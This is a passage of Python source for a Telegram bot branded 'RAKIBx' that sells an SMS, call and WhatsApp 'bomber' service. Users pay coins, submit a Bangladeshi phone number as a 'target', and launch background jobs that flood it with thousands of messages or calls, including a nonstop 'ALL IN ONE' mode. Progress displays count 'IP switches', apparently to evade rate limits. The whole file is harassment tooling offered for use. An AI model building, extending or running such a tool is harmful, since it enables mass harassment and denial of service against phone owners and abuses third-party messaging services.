            f"🔥 **{name_design('Fired')}:** `{fired_total}` | 💥 **{name_design('Hit')}:** `{replied_ok}` | 🩸 **IP:** `{TOTAL_IP_SWITCHES}`\n"
            f"{_build_progress_bar(100 if not stopped else pct)}"
        )
        if live_msg:
            try:
                await live_msg.edit_text(final_card, reply_markup=None, parse_mode="Markdown")
            except Exception:
                pass
        if sender:
            try:
                await sender.send_message(
                    chat_id=chat_id,
                    text=f"⚡ **{name_design('Ready for next target')}**",
                    reply_markup=four_dot_keyboard(),
                    parse_mode="Markdown"
                )
            except Exception:
                pass
    finally:
        await flush_api_request_logs(force=True)
        ACTIVE_TASKS.discard(uid)
        CANCEL_REQUESTS.discard(uid)
        BACKGROUND_TASKS.pop(uid, None)
        BACKGROUND_JOB_META.pop(uid, None)


def launch_detached_background_job(
    chat_id: int,
    phone: str,
    count: int,
    uid: int,
    mode: str = "CALL",
    custom_msg: str = "",
    username: str = "",
    bot_instance=None,
    nonstop: bool = False,
    coin_spent: int = 0,
    wallet_after: int = 0
) -> asyncio.Task:
    task = asyncio.create_task(
        _nonstop_blast_worker(
            chat_id, phone, count, uid, mode, custom_msg, username,
            bot_instance, nonstop, coin_spent, wallet_after
        )
    )
    BACKGROUND_TASKS[uid] = task
    return task


async def _launch_user_bombing_with_token(
    message,
    context: ContextTypes.DEFAULT_TYPE,
    uid: int,
    username: str,
    phone: str,
    cnt: int,
    m_val: str,
    c_msg: str,
    nonstop: bool = False
):
    if is_protected(phone):
        context.user_data.pop("target_phone", None)
        context.user_data.pop("selected_bomber_mode", None)
        context.user_data.pop("custom_sms_input", None)
        return await message.reply_text(
            f"⚔️ **{name_design('PROTECTED TARGET')}!** `{phone}`",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    spent_coins = 0
    rem_after = 0
    if not is_admin(uid):
        ok_tok, rem_after, cost = can_user_attack(uid, message.from_user, deduct=True)
        if not ok_tok:
            context.user_data.pop("target_phone", None)
            context.user_data.pop("selected_bomber_mode", None)
            context.user_data.pop("custom_sms_input", None)
            return await message.reply_text(
                get_no_coin_message(),
                reply_markup=four_dot_keyboard(),
                parse_mode="Markdown"
            )
        spent_coins = cost

    launch_detached_background_job(
        message.chat_id, phone, cnt, uid, mode=m_val, custom_msg=c_msg,
        username=username, bot_instance=message.get_bot(), nonstop=nonstop,
        coin_spent=spent_coins, wallet_after=rem_after
    )


async def handle_user_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    username = update.effective_user.username or ""
    text = (update.message.text or "").strip()

    if is_banned(uid):
        return await update.message.reply_text(f"☠️ **{name_design('You are banned')}**.", reply_markup=ReplyKeyboardRemove(), parse_mode="Markdown")
    if is_user_bot_disabled(uid):
        return await update.message.reply_text(f"⛔ **{name_design('Bot is turned OFF by Admin')}**.", reply_markup=ReplyKeyboardRemove(), parse_mode="Markdown")

    ensure_user(update.effective_user, grant_start_if_empty=True)
    if text:
        try:
            with db() as con:
                con.execute("INSERT INTO user_chat_history(user_id, message_text, created_at) VALUES(?,?,?)", (uid, text[:500], datetime.now(timezone.utc).isoformat()))
                con.commit()
        except Exception:
            pass

    matched_action = _resolve_menu_action(text)
    if matched_action:
        if uid in ACTIVE_TASKS:
            stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton(f"☠️ {name_design('Stop / Off Bot')}", callback_data="user:stop_task")]])
            return await update.message.reply_text(f"⚡ **{name_design('Run in progress! Tap to stop')}:**", reply_markup=stop_kb, parse_mode="Markdown")
        return await _trigger_user_action(matched_action, uid, update.effective_user, update.effective_chat.id, context.application, update.message)

    if uid in ACTIVE_TASKS:
        stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton(f"☠️ {name_design('Stop / Off Bot')}", callback_data="user:stop_task")]])
        return await update.message.reply_text(f"⚡ **{name_design('Run in progress! Tap to stop')}:**", reply_markup=stop_kb, parse_mode="Markdown")

    if context.user_data.get("awaiting_phone"):
        if not is_admin(uid):
            ok_tok, _, _ = can_user_attack(uid, update.effective_user, deduct=False)
            if not ok_tok:
                context.user_data.clear()
                return await update.message.reply_text(get_no_coin_message(), reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        clean_p = ''.join(filter(str.isdigit, text))
        if not is_valid_11_digit_bd(clean_p):
            return await update.message.reply_text(f"☠️ **{name_design('Send valid 11-digit BD number')}** (e.g. `01712345678`):", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        context.user_data.pop("awaiting_phone", None)
        if is_protected(clean_p):
            context.user_data.pop("selected_bomber_mode", None)
            return await update.message.reply_text(f"⚔️ **{name_design('This number is Protected')}!**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

        m_val = context.user_data.get("selected_bomber_mode", "CALL")
        context.user_data["target_phone"] = clean_p

        if m_val == "ALL_IN_ONE":
            context.user_data.pop("target_phone", None)
            context.user_data.pop("selected_bomber_mode", None)
            await _launch_user_bombing_with_token(update.message, context, uid, username, clean_p, 999999999, "ALL_IN_ONE", "", nonstop=True)
            return

        if m_val == "CUSTOM_SMS":
            context.user_data["awaiting_custom_msg"] = True
            return await update.message.reply_text(f"✉️ **{name_design('Type custom SMS (1x)')}:**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

        req_mode = setting("request_mode", "user").lower()
        max_lim = int(setting("max_request_limit", "50000"))
        if req_mode == "set":
            cnt = min(int(setting("fixed_request_count", "500")), max_lim if not is_admin(uid) else 10**7)
            context.user_data.pop("selected_bomber_mode", None)
            context.user_data.pop("target_phone", None)
            await _launch_user_bombing_with_token(update.message, context, uid, username, clean_p, cnt, m_val, "")
            return
        context.user_data["awaiting_count"] = True
        return await update.message.reply_text(f"☠️ **{name_design('How many cycles')}?** ({name_design('Max')}: `{max_lim}`)", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

    if context.user_data.get("awaiting_custom_msg"):
        context.user_data.pop("awaiting_custom_msg", None)
        msg_clean = (text or "").strip() or "Rakibx Custom SMS"
        phone = context.user_data.pop("target_phone", "")
        context.user_data.pop("selected_bomber_mode", None)
        await _launch_user_bombing_with_token(update.message, context, uid, username, phone, 1, "CUSTOM_SMS", msg_clean)
        return

    if context.user_data.get("awaiting_count"):
        digits_c = ''.join(filter(str.isdigit, text))
        if not digits_c or int(digits_c) <= 0:
            return await update.message.reply_text(f"☠️ **{name_design('Send a valid number')}:**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        context.user_data.pop("awaiting_count", None)
        max_lim = int(setting("max_request_limit", "50000"))
        cnt = int(digits_c)
        if cnt > max_lim and not is_admin(uid):
            return await update.message.reply_text(f"⚔️ **{name_design('Max limit is')} `{max_lim}`!**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        phone = context.user_data.pop("target_phone", "")
        m_val = context.user_data.pop("selected_bomber_mode", "CALL")
        await _launch_user_bombing_with_token(update.message, context, uid, username, phone, cnt, m_val, "")
        return

    if context.user_data.pop("awaiting_redeem", False) or text.startswith("/redeem"):
        raw_rc = text.split(" ", 1)[1].strip() if text.startswith("/redeem ") else text
        code = raw_rc.split()[0].upper() if raw_rc else ""
        with db() as con:
            rc = con.execute("SELECT * FROM redeem_codes WHERE code=? AND enabled=1", (code,)).fetchone()
            if not rc or rc["used_count"] >= rc["max_uses"]:
                return await update.message.reply_text(f"☠️ **{name_design('Invalid or expired code')}**.", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
            if con.execute("SELECT 1 FROM user_redemptions WHERE user_id=? AND code=?", (uid, code)).fetchone():
                return await update.message.reply_text(f"⚔️ **{name_design('Code already claimed')}**.", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
            con.execute("INSERT INTO user_redemptions(user_id, code) VALUES(?,?)", (uid, code))
            con.execute("UPDATE redeem_codes SET used_count=used_count+1 WHERE code=?", (code,))
            con.execute("UPDATE users SET credits=credits+? WHERE user_id=?", (rc["credits"], uid))
            con.commit()
        return await update.message.reply_text(f"🎟️ **{name_design('Code')} `{code}` {name_design('claimed')}! +{rc['credits']} {name_design('Coins')}**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

    direct_digits = ''.join(filter(str.isdigit, text))
    if is_valid_11_digit_bd(direct_digits) and len(text) <= 16:
        if not is_admin(uid):
            ok_tok, _, _ = can_user_attack(uid, update.effective_user, deduct=False)
            if not ok_tok:
                return await update.message.reply_text(get_no_coin_message(), reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        if is_protected(direct_digits):
            return await update.message.reply_text(f"⚔️ **{name_design('This number is Protected')}!**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"💣 {name_design('ALL IN ONE')}", callback_data=f"usr_direct:ALL_IN_ONE:{direct_digits}")],
            [InlineKeyboardButton(f"📩 {name_design('SMS')}", callback_data=f"usr_direct:SMS:{direct_digits}"),
             InlineKeyboardButton(f"📞 {name_design('CALL')}", callback_data=f"usr_direct:CALL:{direct_digits}")],
            [InlineKeyboardButton(f"✉️ {name_design('CUSTOM SMS (1X)')}", callback_data=f"usr_direct:CUSTOM_SMS:{direct_digits}"),
             InlineKeyboardButton(f"💬 {name_design('WA')}", callback_data=f"usr_direct:WA:{direct_digits}")]
        ])
        return await update.message.reply_text(
            f"{build_dangerous_header('TARGET DETECTED')}\n☠️ `{direct_digits}`",
            reply_markup=kb,
            parse_mode="Markdown"
        )

    row = get_user(uid)
    rem_tok = int(row["credits"]) if row and row["credits"] is not None else 0
    await update.message.reply_text(
        f"{build_dangerous_header('RAKIBx CONTROL MATRIX')}\n🩸 **{name_design('Coins')}:** **{rem_tok}**",
        reply_markup=four_dot_keyboard(),
        parse_mode="Markdown"
    )


async def _start_polling_resilient(app: Application, name: str, stop_event: asyncio.Event):
    while not stop_event.is_set():
        try:
            await app.updater.start_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)
            break
        except asyncio.CancelledError:
            break
        except Exception as e:
            record_runtime_log("WARN", f"{name} polling retry: {e}")
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=3.0)
            except asyncio.TimeoutError:
                pass


async def _shutdown_bots_cleanly(user_app: Application | None, admin_app: Application | None):
    for uid in list(ACTIVE_TASKS | set(BACKGROUND_TASKS.keys())):
        CANCEL_REQUESTS.add(uid)
    for t in list(BACKGROUND_TASKS.values()):
        if not t.done():
            t.cancel()
    if BACKGROUND_TASKS:
        await asyncio.gather(*list(BACKGROUND_TASKS.values()), return_exceptions=True)
    await flush_api_request_logs(force=True)

    for app in (user_app, admin_app):
        if not app:
            continue
        try:
            if getattr(app, "updater", None) and app.updater.running:
                await app.updater.stop()
        except Exception:
            pass
        try:
            if app.running:
                await app.stop()
        except Exception:
            pass
        try:
            await app.shutdown()
        except Exception:
            pass


async def run_bots():
    global GLOBAL_USER_APPLICATION, GLOBAL_ADMIN_APPLICATION, BOT_SHUTDOWN_EVENT
    danger_startup_animation()
    init_db()
    stop_event = asyncio.Event()
    BOT_SHUTDOWN_EVENT = stop_event
    record_runtime_log("INFO", f"Bots initialized | Owner: {OWNER_ADMIN_ID}")

    user_app = Application.builder().token(USER_BOT_TOKEN).build()
    GLOBAL_USER_APPLICATION = user_app
    user_app.add_handler(CommandHandler("start", start))
    user_app.add_handler(CommandHandler("menu", menu_cmd))
    user_app.add_handler(CommandHandler("redeem", handle_user_text))
    user_app.add_handler(CallbackQueryHandler(callback, pattern=r"^(user:(stop_task|buy_pkg:)|usr:act:|usr_direct:)"))
    user_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_user_text))

    admin_app = Application.builder().token(ADMIN_BOT_TOKEN).build()
    GLOBAL_ADMIN_APPLICATION = admin_app
    admin_app.add_handler(CommandHandler("start", admin_start))
    admin_app.add_handler(CommandHandler("admin", admin_start))
    admin_app.add_handler(CommandHandler("sendstart", send_start_cmd))
    admin_app.add_handler(CallbackQueryHandler(callback))
    admin_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_admin_text))

    ticker_task = asyncio.create_task(_admin_live_ticker_loop())

    print(f"☠️🔥 {name_design('User & Admin Bots RAKIBx OVERDRIVE started')} | {name_design('ENGINE BY RAKIBx')}")
    try:
        await user_app.initialize()
        await admin_app.initialize()
        await _configure_user_bot_menu_button(user_app)
        await user_app.start()
        await admin_app.start()
        await _start_polling_resilient(user_app, "UserBot", stop_event)
        await _start_polling_resilient(admin_app, "AdminBot", stop_event)

        while not stop_event.is_set():
            await flush_api_request_logs(force=False)
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=0.5)
            except asyncio.TimeoutError:
                pass
    finally:
        stop_event.set()
        ticker_task.cancel()
        await _shutdown_bots_cleanly(user_app, admin_app)


if __name__ == "__main__":
    try:
        asyncio.run(run_bots())
    except KeyboardInterrupt:
        print(f"\n☠️ {name_design('Bots stopped cleanly')} | {name_design('ENGINE BY RAKIBx')}")
